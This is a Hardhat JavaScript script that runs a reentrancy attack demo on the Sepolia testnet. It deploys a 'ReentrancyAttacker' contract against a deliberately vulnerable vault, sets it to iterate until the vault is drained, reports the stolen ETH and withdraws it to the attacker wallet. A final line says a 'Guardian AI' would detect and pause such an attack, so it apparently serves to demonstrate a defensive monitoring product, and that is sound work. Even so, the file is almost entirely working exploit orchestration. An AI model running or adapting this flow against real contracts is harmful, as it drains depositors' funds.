const { ethers } = require("hardhat");
const fs = require("fs");
const path = require("path");

async function main() {
    console.log("═".repeat(60));
    console.log("⚔️  Running Reentrancy Attack Demo");
    console.log("═".repeat(60));

    // Load deployment info
    const deploymentPath = path.join(__dirname, "..", "deployments", "vault-deployment.json");
    if (!fs.existsSync(deploymentPath)) {
        console.error("❌ No deployment found. Run 'npm run deploy' first.");
        process.exit(1);
    }

    const deployment = JSON.parse(fs.readFileSync(deploymentPath, "utf8"));
    const vaultAddress = deployment.proxyAddress;

    // Get signers
    const [deployer, attackerSigner] = await ethers.getSigners();
    
    console.log("\n📍 Vault Address:", vaultAddress);
    console.log("📍 Attacker Wallet:", attackerSigner.address);

    // Connect to vault
    const VulnerableVault = await ethers.getContractFactory("VulnerableVault");
    const vault = VulnerableVault.attach(vaultAddress);

    // Check if vault has funds
    let vaultBalance = await vault.getVaultBalance();
    console.log("\n💰 Current vault balance:", ethers.formatEther(vaultBalance), "ETH");

    if (vaultBalance === 0n) {
        console.error("❌ Vault is empty. Please deposit some ETH first using the frontend.");
        process.exit(1);
    }

    console.log("✅ Vault has funds - ready to attack!");

    // Deploy attacker contract
    console.log("\n🦹 Deploying attacker contract...");
    console.log("   (This may take 30-60 seconds on Sepolia...)");
    const ReentrancyAttacker = await ethers.getContractFactory("ReentrancyAttacker", attackerSigner);
    const attacker = await ReentrancyAttacker.deploy(vaultAddress, {
        gasLimit: 1500000,
        gasPrice: ethers.parseUnits("10", "gwei") // Higher gas for faster mining
    });
    console.log("   Waiting for deployment confirmation...");
    await attacker.waitForDeployment();
    const attackerAddress = await attacker.getAddress();
    console.log("📍 Attacker contract:", attackerAddress);

    // Configure attack - use 0.02 ETH for low balance wallet
    const attackAmount = ethers.parseEther("0.02");
    const maxAttacks = 100; // High limit to drain entire vault
    await attacker.connect(attackerSigner).setMaxAttacks(maxAttacks);
    console.log("\n⚙️ Attack configuration:");
    console.log("   Attack amount:", ethers.formatEther(attackAmount), "ETH");
    console.log("   Max iterations:", maxAttacks, "(will drain entire vault)");
    
    // Check attacker has enough ETH
    const attackerBalance = await ethers.provider.getBalance(attackerSigner.address);
    console.log("   Attacker balance:", ethers.formatEther(attackerBalance), "ETH");
    
    if (attackerBalance < ethers.parseEther("0.03")) {
        console.error("\n❌ Attacker needs at least 0.03 ETH (0.02 for attack + gas)");
        console.error("   Get Sepolia ETH from: https://sepoliafaucet.com/");
        process.exit(1);
    }

    // Pre-attack state
    const vaultBalanceBefore = await vault.getVaultBalance();
    const attackerEthBefore = await ethers.provider.getBalance(attackerSigner.address);
    
    console.log("\n📊 Pre-attack state:");
    console.log("   Vault balance:", ethers.formatEther(vaultBalanceBefore), "ETH");
    console.log("   Attacker wallet:", ethers.formatEther(attackerEthBefore), "ETH");

    // Execute attack
    console.log("\n⚔️  LAUNCHING REENTRANCY ATTACK...\n");
    
    try {
        const attackTx = await attacker.connect(attackerSigner).attack({
            value: attackAmount,
            gasLimit: 800000, // Higher gas limit for more iterations
            gasPrice: ethers.parseUnits("10", "gwei")
        });
        const receipt = await attackTx.wait();

        // Post-attack state
        const vaultBalanceAfter = await vault.getVaultBalance();
        const attackerContractBalance = await attacker.getBalance();
        const attackCount = await attacker.attackCount();

        console.log("─".repeat(60));
        console.log("📊 Post-attack state:");
        console.log("   Vault balance:", ethers.formatEther(vaultBalanceAfter), "ETH");
        console.log("   Attacker contract stole:", ethers.formatEther(attackerContractBalance), "ETH");
        console.log("   Reentrancy iterations:", attackCount.toString());
        console.log("   Gas used:", receipt.gasUsed.toString());
        console.log("─".repeat(60));

        if (attackerContractBalance > attackAmount) {
            const stolen = attackerContractBalance - attackAmount;
            console.log("\n💀💀💀 ATTACK SUCCESSFUL! 💀💀💀");
            console.log(`Stole ${ethers.formatEther(stolen)} ETH extra beyond initial deposit!`);
        }

        // Withdraw stolen funds to attacker wallet
        console.log("\n💸 Withdrawing stolen funds to attacker wallet...");
        await attacker.connect(attackerSigner).withdrawFunds();
        
        const attackerEthAfter = await ethers.provider.getBalance(attackerSigner.address);
        console.log("   Attacker wallet now:", ethers.formatEther(attackerEthAfter), "ETH");

    } catch (error) {
        console.log("⚠️  Attack failed:", error.message?.slice(0, 100));
    }

    console.log("\n" + "═".repeat(60));
    console.log("Demo complete! The vault was exploited via reentrancy.");
    console.log("In production, Guardian AI would detect and pause this.");
    console.log("═".repeat(60) + "\n");
}

main()
    .then(() => process.exit(0))
    .catch((error) => {
        console.error("❌ Error:", error);
        process.exit(1);
    });
